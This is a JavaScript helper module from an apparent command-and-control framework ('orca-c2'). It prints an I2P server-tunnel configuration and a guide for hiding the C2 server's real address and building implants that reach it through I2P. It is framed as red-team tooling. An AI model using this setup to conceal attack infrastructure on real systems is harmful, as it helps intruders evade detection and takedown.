/*
 * utils/i2p.js — operator-side helpers for exposing the C2 over I2P.
 *
 * The C2 server itself keeps listening on the loopback/LAN port (config.js).
 * An I2P router on the operator's machine forwards an I2P "server tunnel" to
 * that local port. Implants then reach the server only through their own I2P
 * router, so the operator box never needs a public IP / port forward and the
 * real C2 address stays hidden (authorized red-team engagements).
 *
 * Run `node utils/i2p.js` to print the tunnel setup guide.
 */

import { fileURLToPath } from 'url';
import net from 'net';

/* ------------------------------------------------------------------ */
/*  Small predicate helpers                                            */
/* ------------------------------------------------------------------ */

export function isI2pHostname(host) {
  if (!host) return false;
  const h = String(host).toLowerCase().replace(/\.$/, '');
  return h.endsWith('.i2p');
}

export function isI2pUrl(url) {
  try {
    return isI2pHostname(new URL(url).hostname);
  } catch {
    return false;
  }
}

/* ------------------------------------------------------------------ */
/*  Quick reachability probe (loopback only)                           */
/* ------------------------------------------------------------------ */

export function isLocalI2pSocksUp(timeoutMs = 1200) {
  return new Promise((resolve) => {
    const sock = net.connect(4447, '127.0.0.1');
    const done = (ok) => {
      sock.destroy();
      resolve(ok);
    };
    sock.setTimeout(timeoutMs);
    sock.once('connect', () => done(true));
    sock.once('timeout', () => done(false));
    sock.once('error', () => done(false));
  });
}

/* ------------------------------------------------------------------ */
/*  Server-tunnel configuration guide                                  */
/* ------------------------------------------------------------------ */

export function serverTunnelConf({
  tunnelName = 'orca-c2',
  i2pPort = 3010,
  localPort = 3010
} = {}) {
  return [
    `[${tunnelName}]`,
    'type = server',
    'host = 127.0.0.1',
    `hostport = ${localPort}`,
    `keys = ${tunnelName}-keys.dat`,
    `inbound.length = 2`,
    `outbound.length = 2`,
    `i2p port = ${i2pPort}`
  ].join('\n');
}

export function i2pGuide(opts) {
  const conf = serverTunnelConf(opts);
  const { i2pPort = 3010, localPort = 3010 } = opts || {};

  return [
    '────────────────────────── I2P server-tunnel setup ──────────────────────────',
    'Run an I2P router (i2pd or the Java I2P router) on THIS operator box.',
    '',
    '1) i2pd: append the lines below to <i2pd-dir>/tunnels.conf and restart i2pd:',
    '',
    ...conf.split('\n').map((l) => '   ' + l),
    '',
    '   Java I2P: open http://127.0.0.1:7657/i2ptunnelmgr and add a "server',
    `   tunnel" that forwards to 127.0.0.1:${localPort}.`,
    '',
    '2) Copy the generated .b32.i2p destination name from the router console',
    '   (i2pd: http://127.0.0.1:7070  |  Java: http://127.0.0.1:7657).',
    '',
    `3) Build implants with that destination as the gateway, e.g.:`,
    `   build_artifact.bat Agent ws://<your-b32>.i2p:${i2pPort}`,
    '',
    '   Every target must run its own I2P router; the implant only reaches its',
    '   local SOCKS proxy (127.0.0.1:4447) and everything else is tunnelled and',
    '   mixed inside the distributed I2P network (no public C2 endpoint needed).',
    '──────────────────────────────────────────────────────────────────────────────'
  ].join('\n');
}

/* ------------------------------------------------------------------ */
/*  Self-run: `node utils/i2p.js` prints the guide (and probes)        */
/* ------------------------------------------------------------------ */

if (process.argv[1] === fileURLToPath(import.meta.url)) {
  console.log(i2pGuide());
  console.log('');
  isLocalI2pSocksUp()
    .then((up) => {
      console.log(up
        ? '[i2p] local SOCKS proxy on 127.0.0.1:4447 is UP — ready to route implants.'
        : '[i2p] no local SOCKS proxy detected on 127.0.0.1:4447 (start i2pd / I2P first).');
    })
    .catch(() => {});
}
